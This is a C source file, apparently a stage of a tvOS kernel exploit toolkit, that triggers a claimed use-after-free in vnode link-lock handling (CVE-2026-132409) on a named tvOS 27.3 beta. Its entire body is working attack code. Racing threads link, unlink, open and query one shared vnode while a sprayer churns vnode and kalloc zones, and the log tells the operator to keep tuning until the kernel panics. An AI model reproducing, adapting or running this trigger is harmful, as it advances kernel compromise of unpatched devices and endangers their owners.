/* trigger_vnode.c - vnode link-lock UAF trigger (CVE-2026-132409)
 * Confirmed-live in tvOS 27.3 beta 24K5286g: the 27.3 fix marker
 * "vnode_link_lock_suspended" is ABSENT in kernelcache.release.j255.
 *
 * v2: sandbox-safe workdir (TMPDIR), verified setup, and a real
 * link()/unlink()/open()/getattrlist() race against a single victim vnode
 * (the shape that hits vnode_link_lock_wait and the iocount/link-count
 * interplay), plus continuous file spray to keep vnode/kalloc zones hot.
 */
#include "runner.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <errno.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <sys/attr.h>

#define NFILES   256
#define NTHREADS 8

static volatile int g_stop = 0;

/* per-thread op counters - the on-device log is the progress oracle */
static struct {
    unsigned long relink, unlink, openv, getattr, spray, reopen;
} c;

static char g_dir[256];
static char g_alias[300], g_victim[300];

static int hold_vnode(const char *path) {
    struct attrlist al;
    memset(&al, 0, sizeof(al));
    al.bitmapcount = ATTR_BIT_MAP_COUNT;
    al.commonattr  = ATTR_CMN_NAME | ATTR_CMN_OBJTYPE | ATTR_CMN_FULLPATH;
    char buf[1024];
    return getattrlist(path, &al, buf, sizeof(buf), 0);
}

/* ---- race threads against the victim vnode ---- */

static void *relinker(void *arg) {           /* link(alias -> victim) */
    (void)arg;
    while (!g_stop) {
        if (link(g_alias, g_victim) == 0) c.relink++;
        else if (errno != EEXIST) continue;  /* victim missing for a moment is fine */
    }
    return NULL;
}

static void *unlinker(void *arg) {           /* unlink(victim) - drops last ref */
    (void)arg;
    while (!g_stop) {
        if (unlink(g_victim) == 0) c.unlink++;
    }
    return NULL;
}

static void *opener(void *arg) {             /* open/close(victim) - holds io refs */
    (void)arg;
    while (!g_stop) {
        int fd = open(g_victim, O_RDONLY);
        if (fd >= 0) { c.openv++; close(fd); }
    }
    return NULL;
}

static void *getattrspam(void *arg) {        /* getattrlist(victim) - locks the name */
    (void)arg;
    while (!g_stop) {
        if (hold_vnode(g_victim) == 0) c.getattr++;
    }
    return NULL;
}

static void *sprayer(void *arg) {            /* vnode/zone churn */
    (void)arg;
    unsigned seed = 0x1234abcd;
    char p[300];
    while (!g_stop) {
        int i = rand_r(&seed) % NFILES;
        snprintf(p, sizeof(p), "%s/f%03d", g_dir, i);
        int fd = open(p, O_CREAT | O_RDWR, 0600);
        if (fd >= 0) { pwrite(fd, "x", 1, 0); close(fd); c.spray++; }
        else {
            snprintf(p, sizeof(p), "%s/f%03d", g_dir, (i + 3) % NFILES);
            fd = open(p, O_CREAT | O_RDWR, 0600);
            if (fd >= 0) { close(fd); c.reopen++; }
        }
        if ((rand_r(&seed) & 3) == 0) {      /* recycle some to churn the zone */
            snprintf(p, sizeof(p), "%s/f%03d", g_dir, (i + 11) % NFILES);
            if (unlink(p) == 0) c.reopen++;
        }
    }
    return NULL;
}

static void *monitor(void *arg) {
    (void)arg;
    int ticks = 0;
    while (!g_stop) {
        for (int i = 0; i < 20 && !g_stop; i++) usleep(50 * 1000);
        ticks++;
        tvos_logf("[vnode] t%02ds link=%lu unlink=%lu open=%lu getattr=%lu spray=%lu",
                  ticks, c.relink, c.unlink, c.openv, c.getattr, c.spray);
    }
    return NULL;
}

int trigger_vnode_link_lock(int mode) {
    (void)mode;
    tvos_logf("[vnode] v2 stage start: real link/unlink race on one victim");

    if (tvos_workdir(g_dir, sizeof(g_dir)) != 0) {
        tvos_logf("[vnode] no writable workdir - stage aborted");
        return -1;
    }

    /* --- setup: a real alias/victim pair whose vnode we race --- */
    snprintf(g_alias,  sizeof(g_alias),  "%s/victimA", g_dir);
    snprintf(g_victim, sizeof(g_victim), "%s/victimB", g_dir);
    unlink(g_alias); unlink(g_victim);

    int fa = open(g_alias, O_CREAT | O_RDWR | O_EXCL, 0600);
    if (fa < 0) { tvos_logf("[vnode] create alias: %s", strerror(errno)); return -1; }
    pwrite(fa, "victim-inode", 12, 0);
    fsync(fa);
    if (link(g_alias, g_victim) != 0) {
        tvos_logf("[vnode] link alias->victim: %s", strerror(errno));
        close(fa); return -1;
    }
    close(fa);                                   /* both names share one vnode */

    /* verify we can actually see it (sanity: setup really worked) */
    char buf[1024];
    struct stat st;
    if (stat(g_victim, &st) != 0) { tvos_logf("[vnode] stat victim: %s", strerror(errno)); return -1; }
    tvos_logf("[vnode] victim ready: nlink=%lu size=%lld - racing", (unsigned long)st.st_nlink, (long long)st.st_size);

    /* --- zone churn spray upfront --- */
    char p[300];
    int made = 0;
    for (int i = 0; i < NFILES; i++) {
        snprintf(p, sizeof(p), "%s/f%03d", g_dir, i);
        int fd = open(p, O_CREAT | O_RDWR, 0600);
        if (fd >= 0) { pwrite(fd, "spray", 5, 0); close(fd); made++; }
    }
    tvos_logf("[vnode] sprayed %d/%d files", made, NFILES);

    /* --- race --- */
    pthread_t th[6];
    pthread_create(&th[0], NULL, relinker,   NULL);
    pthread_create(&th[1], NULL, unlinker,   NULL);
    pthread_create(&th[2], NULL, opener,     NULL);
    pthread_create(&th[3], NULL, getattrspam, NULL);
    pthread_create(&th[4], NULL, sprayer,    NULL);
    pthread_create(&th[5], NULL, monitor,    NULL);

    const char *secs = getenv("TVOS_VNODE_SECS");
    int window = secs ? atoi(secs) : 90;
    if (window < 5) window = 5;
    tvos_logf("[vnode] race window: %ds (victimB constantly relinked vs unlinked)", window);
    for (int i = 0; i < window && !g_stop; i++) usleep(1000 * 1000);

    g_stop = 1;
    for (int i = 0; i < 6; i++) pthread_join(th[i], NULL);

    tvos_logf("[vnode] race done: link=%lu unlink=%lu open=%lu getattr=%lu spray=%lu",
              c.relink, c.unlink, c.openv, c.getattr, c.spray);
    tvos_logf("[vnode] oracle: if no panic log, tighten timing/spray pattern and rerun");
    unlink(g_alias); unlink(g_victim);
    return -1;
}